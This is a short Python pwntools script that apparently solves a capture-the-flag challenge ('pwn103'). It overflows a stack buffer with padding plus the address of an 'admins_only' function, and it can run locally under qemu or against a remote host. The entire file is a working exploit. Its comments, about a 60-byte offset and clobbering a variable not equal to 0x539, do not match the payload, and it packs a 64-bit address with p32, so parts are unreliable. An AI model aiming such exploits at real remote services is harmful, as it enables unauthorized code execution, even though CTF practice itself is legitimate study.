#!/usr/bin/env python3
from pwn import *

context.binary = ELF('./pwn103.pwn103', checksec=True)

# This host is aarch64, the binary is x86-64, so run it under qemu for offline testing.
QEMU = ['qemu-x86_64', '-L', '/usr/x86_64-linux-gnu']

def start():
    if args.REMOTE:                      # run:  python3 solution.py REMOTE HOST=<ip> PORT=<port>
        return remote(args.HOST, int(args.PORT))
    return process(QEMU + [context.binary.path])

admin_only_address = p32(context.binary.symbols.admins_only)
     # 60 bytes from buffer start to the check variable
payload = b"A" * 0x20 + b"C" * 0x8 + admin_only_address       # +4 bytes: clobber the variable with anything != 0x539

io = start()
#io.recvuntil(b"briyani:") 
io.recv()
io.sendline(3)
io.recv()                # prompt printed just before gets()
io.sendline(payload)
io.interactive()
